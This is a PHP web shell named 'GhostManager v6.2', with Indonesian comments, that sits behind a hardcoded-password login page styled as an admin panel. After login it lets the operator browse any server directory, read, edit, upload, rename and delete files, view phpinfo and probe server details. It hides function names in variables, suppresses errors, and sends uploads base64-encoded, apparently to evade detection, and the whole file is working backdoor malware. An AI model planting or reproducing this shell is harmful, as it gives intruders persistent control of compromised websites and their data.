<?php
/**
 * GhostManager v6.2 - SV2 (REPAIR VERSION)
 * Perbaikan: Output Buffering, Session Guard, dan Clean Path
 */

// Menahan output agar header() tidak error
ob_start();

// --- CONFIGURATION ---
$password = "localroot1337"; 

// --- SESSION ENGINE ---
@ini_set('session.gc_maxlifetime', 31536000); 
@session_set_cookie_params(31536000);
session_start();

// --- LOGIN GATEKEEPER ---
if (isset($_GET['logout'])) {
    session_destroy();
    header("Location: " . strtok($_SERVER["REQUEST_URI"], '?')); 
    exit;
}

if (!isset($_SESSION['logged_in']) || $_SESSION['logged_in'] !== true) {
    if (isset($_POST['pass']) && $_POST['pass'] === $password) {
        $_SESSION['logged_in'] = true;
        header("Location: " . $_SERVER['PHP_SELF']); 
        exit;
    } else {
        ?>
        <!DOCTYPE html>
        <html><head><title>AKSES ADMIN PANEL DASHBOARD</title>
        <meta name="viewport" content="width=device-width, initial-scale=1">
        <style>
            :root { --main: #00ff41; --bg: #0a0a0a; }
            body { background: var(--bg); color: var(--main); font-family: 'Segoe UI', sans-serif; display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; }
            .login-box { background: #111; padding: 40px; border-radius: 8px; border: 1px solid #222; text-align: center; }
            .logo { font-size: 24px; font-weight: bold; letter-spacing: 5px; margin-bottom: 30px; color: #fff; text-shadow: 0 0 10px var(--main); }
            input { background: #000; border: 1px solid #333; color: var(--main); padding: 12px; width: 250px; text-align: center; margin-bottom: 20px; outline: none; border-radius: 4px; border: 1px solid var(--main); }
            button { background: var(--main); color: #000; border: none; padding: 12px 30px; cursor: pointer; font-weight: bold; border-radius: 4px; width: 100%; transition: 0.3s; }
            button:hover { background: #fff; box-shadow: 0 0 15px var(--main); }
        </style></head>
        <body><div class="login-box"><div class="logo">{L} ADMIN LOGIN</div><form method="post"><input type="password" name="pass" placeholder="ACCESS CODE" autofocus required><br><button type="submit">Unlock System</button></form></div></body></html>
        <?php 
        ob_end_flush();
        exit;
    }
}

// --- PHP INFO VIEW ---
if (isset($_GET['phpinfo'])) {
    phpinfo(); exit;
}

// --- PATH ENGINE ---
$current_dir = isset($_GET['p']) ? $_GET['p'] : (isset($_SESSION['last_p']) ? $_SESSION['last_p'] : getcwd());
$current_dir = str_replace('\\', '/', realpath($current_dir));
if (!$current_dir || !is_dir($current_dir)) {
    $current_dir = str_replace('\\', '/', getcwd());
}
$current_dir = rtrim($current_dir, '/');
$_SESSION['last_p'] = $current_dir;

// --- CORE UTILITIES ---
$f_write   = 'file_put_contents';
$f_read    = 'file_get_contents';
$f_decode  = 'base64_decode';

// --- ACTION HANDLERS ---
// [Logika save, rename, delete tetap sama seperti kode Anda sebelumnya]
if (isset($_POST['save_b64']) && isset($_POST['fn'])) {
    $target_file = $current_dir . '/' . basename($_POST['fn']);
    @$f_write($target_file, $f_decode($_POST['save_b64']));
    header("Location: ?p=".urlencode($current_dir)); exit;
}

if (isset($_POST['new_n'])) {
    $target = $current_dir . '/' . basename($_POST['new_n']);
    $_POST['type'] == 'dir' ? @mkdir($target, 0755) : @$f_write($target, '');
    header("Location: ?p=".urlencode($current_dir)); exit;
}

if (isset($_POST['old_n']) && isset($_POST['new_name'])) {
    $old = $current_dir . '/' . basename($_POST['old_n']);
    $new = $current_dir . '/' . basename($_POST['new_name']);
    if (file_exists($old)) { @rename($old, $new); }
    header("Location: ?p=".urlencode($current_dir)); exit;
}

if (isset($_GET['del'])) {
    $t = $current_dir . '/' . basename($_GET['del']);
    is_dir($t) ? @rmdir($t) : @unlink($t);
    header("Location: ?p=".urlencode($current_dir)); exit;
}

function getPerms($path) {
    $p = decoct(@fileperms($path) & 0777);
    return str_pad($p, 3, '0', STR_PAD_LEFT);
}

function checkFunc($f) {
    return function_exists($f) ? "<span style='color:#00ff41'>ON</span>" : "<span style='color:red'>OFF</span>";
}
?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <title>Sentinel | <?php echo htmlspecialchars(basename($current_dir)); ?></title>
    <style>
        :root { --main: #00ff41; --bg: #0d0d0d; --card: #161616; --border: #2a2a2a; --text: #cccccc; }
        body { background: var(--bg); color: var(--text); font-family: 'Consolas', monospace; margin: 0; font-size: 13px; }
        .nav { background: #000; border-bottom: 1px solid var(--border); padding: 10px 0; position: sticky; top: 0; z-index: 100; }
        .nav-inner { max-width: 1250px; margin: 0 auto; display: flex; justify-content: space-between; align-items: center; padding: 0 20px; }
        .container { max-width: 1250px; margin: 20px auto; padding: 0 20px; }
        .info-grid { display: grid; grid-template-columns: repeat(auto-fit, minmax(250px, 1fr)); gap: 10px; margin-bottom: 20px; }
        .info-card { background: #111; border: 1px solid var(--border); padding: 10px; border-radius: 4px; }
        .info-card h4 { margin: 0 0 8px 0; color: var(--main); font-size: 11px; text-transform: uppercase; }
        .card { background: var(--card); border: 1px solid var(--border); padding: 15px; border-radius: 4px; margin-bottom: 20px; }
        .card-title { color: var(--main); font-weight: bold; margin-bottom: 15px; display: block; border-left: 3px solid var(--main); padding-left: 10px; }
        table { width: 100%; border-collapse: collapse; background: var(--card); }
        th { background: #1f1f1f; padding: 12px; text-align: left; color: #888; font-size: 11px; }
        td { padding: 10px; border-bottom: 1px solid #222; }
        .writable { color: var(--main); }
        .not-writable { color: #ff4444; }
        .btn { background: var(--main); color: #000; border: none; padding: 8px 15px; border-radius: 2px; font-weight: bold; cursor: pointer; text-decoration: none; display: inline-block; }
        .btn-red { background: #ff4444; color: #fff; text-decoration: none; padding: 5px 10px; border-radius: 2px; }
        .input-dark { background: #000; border: 1px solid #333; color: var(--main); padding: 8px; border-radius: 2px; outline: none; }
        .path-bar a { color: var(--main); text-decoration: none; }
    </style>
</head>
<body>

<div class="nav">
    <div class="nav-inner">
        <div class="path-bar"><strong>SERVER:</strong> <?php echo php_uname('n'); ?></div>
        <div>
            <a href="?phpinfo=true" target="_blank" class="btn" style="margin-right:10px;">PHP INFO</a>
            <a href="?logout=true" class="btn-red">LOGOUT</a>
        </div>
    </div>
</div>

<div class="container">
    <div class="info-grid">
        <div class="info-card">
            <h4>System Info</h4>
            PHP: <?php echo phpversion(); ?><br>
            User: <?php echo get_current_user(); ?> (<?php echo getmyuid(); ?>)
        </div>
        <div class="info-card">
            <h4>Function Tools</h4>
            cURL: <?php echo checkFunc('curl_init'); ?> | MySQL: <?php echo checkFunc('mysqli_connect'); ?>
        </div>
        <div class="info-card">
            <h4>Workdir Status</h4>
            Status: <?php echo is_writable($current_dir) ? '<span class="writable">WRITABLE</span>' : '<span class="not-writable">FIXED</span>'; ?><br>
            Perms: <?php echo getPerms($current_dir); ?>
        </div>
    </div>

    <div class="card">
        <span class="card-title">PATH FOLDER # </span>
        <div class="path-bar">
            <?php 
                $parts = array_filter(explode('/', $current_dir));
                echo "Current: <a href='?p=/'>/</a>";
                $accum = '';
                foreach($parts as $part) {
                    $accum .= '/' . $part;
                    echo "<a href='?p=".urlencode($accum)."'>".htmlspecialchars($part)."</a>/";
                }
            ?>
        </div>
    </div>

    <?php if(isset($_GET['edit'])): 
        $file_path = $current_dir . '/' . basename($_GET['edit']);
        $code = is_file($file_path) ? $f_read($file_path) : '';
    ?>
        <div class="card">
            <span class="card-title">EDITOR: <?php echo htmlspecialchars(basename($_GET['edit'])); ?></span>
            <form id="editor_form" method="post">
                <input type="hidden" name="fn" value="<?php echo htmlspecialchars(basename($_GET['edit'])); ?>">
                <input type="hidden" name="save_b64" id="editor_b64">
                <textarea id="editor_area" style="width:100%; height:450px; background:#000; color:var(--main); border:1px solid #333; padding:10px; font-family:monospace;"><?php echo htmlspecialchars($code); ?></textarea>
                <div style="margin-top:15px;">
                    <button type="button" class="btn" onclick="saveFile()">SAVE CHANGES</button>
                    <a href="?p=<?php echo urlencode($current_dir); ?>" class="btn-red" style="margin-left:10px;">BACK</a>
                </div>
            </form>
        </div>

    <?php elseif(isset($_GET['rename'])): ?>
        <div class="card">
            <span class="card-title">RENAME: <?php echo htmlspecialchars($_GET['rename']); ?></span>
            <form method="post">
                <input type="hidden" name="old_n" value="<?php echo htmlspecialchars($_GET['rename']); ?>">
                <input name="new_name" value="<?php echo htmlspecialchars($_GET['rename']); ?>" class="input-dark" style="width:300px;" autofocus>
                <button type="submit" class="btn">RENAME</button>
                <a href="?p=<?php echo urlencode($current_dir); ?>" class="btn-red" style="margin-left:10px;">CANCEL</a>
            </form>
        </div>

    <?php else: ?>
        <div class="info-grid">
            <div class="card">
                <span class="card-title">NEW ITEM</span>
                <form method="post">
                    <input name="new_n" placeholder="Name..." required class="input-dark">
                    <select name="type" class="input-dark">
                        <option value="file">FILE</option>
                        <option value="dir">DIR</option>
                    </select>
                    <button type="submit" class="btn">CREATE</button>
                </form>
            </div>
            <div class="card">
                <span class="card-title">FAST UPLOAD</span>
                <input type="file" id="file_input">
                <button type="button" class="btn" onclick="startUpload()">UPLOAD</button>
            </div>
        </div>

        <table>
            <thead>
                <tr>
                    <th>NAME</th><th>SIZE</th><th>PERMS</th><th>STATUS</th><th>ACTIONS</th>
                </tr>
            </thead>
            <tbody>
                <tr>
                    <td><a href="?p=<?php echo urlencode(dirname($current_dir)); ?>" style="color:yellow;">.. Parent Directory</a></td>
                    <td>-</td><td>-</td><td>-</td><td>-</td>
                </tr>
                <?php
                $items = @scandir($current_dir) ?: [];
                foreach ($items as $item) {
                    if ($item == '.' || $item == '..') continue;
                    $full = $current_dir . '/' . $item;
                    $is_d = is_dir($full);
                    $writable = is_writable($full);
                    echo "<tr>
                        <td>".($is_d ? "📁 <a href='?p=".urlencode($full)."' style='color:#fff;'>$item</a>" : "📄 <a href='?p=".urlencode($current_dir)."&edit=".urlencode($item)."' style='color:#aaa;'>$item</a>")."</td>
                        <td>".($is_d ? 'DIR' : round(@filesize($full)/1024, 2).' KB')."</td>
                        <td>".getPerms($full)."</td>
                        <td class='".($writable ? 'writable' : 'not-writable')."'>".($writable ? 'Writable' : 'Not Writable')."</td>
                        <td>
                            <a href='?p=".urlencode($current_dir)."&rename=".urlencode($item)."' title='Rename'>✏️</a>
                            <a href='?p=".urlencode($current_dir)."&del=".urlencode($item)."' onclick='return confirm(\"Hapus?\")' title='Delete' style='margin-left:10px;'>🗑️</a>
                        </td>
                    </tr>";
                }
                ?>
            </tbody>
        </table>
    <?php endif; ?>
</div>

<form id="upload_tunnel" method="post" style="display:none;"><input type="hidden" name="fn" id="t_fn"><input type="hidden" name="save_b64" id="t_b64"></form>

<script>
function saveFile(){
    const content = document.getElementById('editor_area').value;
    const b64 = btoa(unescape(encodeURIComponent(content)));
    document.getElementById('editor_b64').value = b64;
    document.getElementById('editor_form').submit();
}
function startUpload() {
    const file = document.getElementById('file_input').files[0];
    if(!file) return alert('Pilih file!');
    const reader = new FileReader();
    reader.onload = function(e) {
        document.getElementById('t_fn').value = file.name;
        document.getElementById('t_b64').value = e.target.result.split(',')[1];
        document.getElementById('upload_tunnel').submit();
    };
    reader.readAsDataURL(file);
}
</script>
</body>
</html>
<?php ob_end_flush(); ?>